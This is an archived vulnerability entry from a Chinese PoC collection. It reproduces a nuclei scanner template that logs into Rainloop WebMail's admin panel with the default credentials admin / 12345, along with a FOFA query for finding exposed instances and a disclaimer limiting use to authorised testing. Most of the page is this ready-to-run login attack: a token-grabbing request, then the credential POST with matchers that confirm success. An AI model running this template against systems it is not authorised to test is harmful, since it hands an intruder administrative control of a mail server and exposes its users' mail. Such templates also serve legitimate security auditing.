---
title: 'rainloop-default-login: Rainloop WebMail - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: rainloop
product: Rainloop WebMail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rainloop/rainloop-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ablIZc57IOebshsol4r_pCJKdpmXlhf23nHdmIJ4-YUI5ed9RtsLLURFaJIzXNqQ-VsJ9_SUDa8ILYFUuBQ4pdXKbF4gOTqVYNJh
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rainloop/rainloop-default-login.yaml
- https://www.rainloop.net/docs/configuration/
- https://discourse.mailinabox.email/t/solved-rainloop-how-to-access-their-admin-panel/2305
- https://github.com/hardware/mailserver/wiki/Rainloop-initial-configuration
- https://help.nextcloud.com/t/how-can-i-login-to-rainloop/7561
- https://www.digitalocean.com/community/tutorials/installing-the-rainloop-email-client-on-ajenti-v
- https://landchad.net/rainloop/
- https://eugenegrechko.com/blog/How-to-Setup-RainLoop-on-Ubuntu-Server-18.04
- https://github.com/RainLoop/rainloop-webmail/issues/697
- https://github.com/RainLoop/rainloop-webmail/issues/28
---

# rainloop-default-login: Rainloop WebMail - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ablIZc57IOebshsol4r_pCJKdpmXlhf23nHdmIJ4-YUI5ed9RtsLLURFaJIzXNqQ-VsJ9_SUDa8ILYFUuBQ4pdXKbF4gOTqVYNJh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rainloop WebMail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rainloop WebMail default admin login credentials were successful.fofa: app="RAINLOOP-WebMail"

## PoC

```yaml
id: rainloop-default-login

info:
  name: Rainloop WebMail - Default Admin Login
  author: For3stCo1d
  severity: high
  description: Rainloop WebMail default admin login credentials were successful.
  reference:
    - https://github.com/RainLoop/rainloop-webmail/issues/28
  classification:
    cpe: cpe:2.3:a:rainloop:webmail:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: rainloop
    product: webmail
    fofa-query: app="RAINLOOP-WebMail"
  tags: default-login,rainloop,webmail,foss,vuln

http:
  - raw:
      - |
        GET /?/AdminAppData@no-mobile-0/0/15503332983847185/ HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /?/Ajax/&q[]=/0/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        Login={{user}}&Password={{pass}}&Action=AdminLogin&XToken={{token}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - 12345

    extractors:
      - type: regex
        name: token
        internal: true
        group: 1
        regex:
          - 'token":"(.+?)"'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"Action":"AdminLogin"'
          - '"Result":true'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ee6e9e529fa922696a23ff6932b2f3e211b7c8cbc982ad31b68da061b7523cb50220457d37a4df2b9f3aa7f8e2fa11dcc32598dc48b7e3856bee4695fca2ad20fb07:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rainloop-default-login-rainloop-webmail-default-admin-login.yaml`](../../pocs/2025/2025_rainloop-default-login-rainloop-webmail-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rainloop/rainloop-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rainloop/rainloop-default-login.yaml
- https://www.rainloop.net/docs/configuration/
- https://discourse.mailinabox.email/t/solved-rainloop-how-to-access-their-admin-panel/2305
- https://github.com/hardware/mailserver/wiki/Rainloop-initial-configuration
- https://help.nextcloud.com/t/how-can-i-login-to-rainloop/7561
- https://www.digitalocean.com/community/tutorials/installing-the-rainloop-email-client-on-ajenti-v
- https://landchad.net/rainloop/
- https://eugenegrechko.com/blog/How-to-Setup-RainLoop-on-Ubuntu-Server-18.04
- https://github.com/RainLoop/rainloop-webmail/issues/697
- https://github.com/RainLoop/rainloop-webmail/issues/28
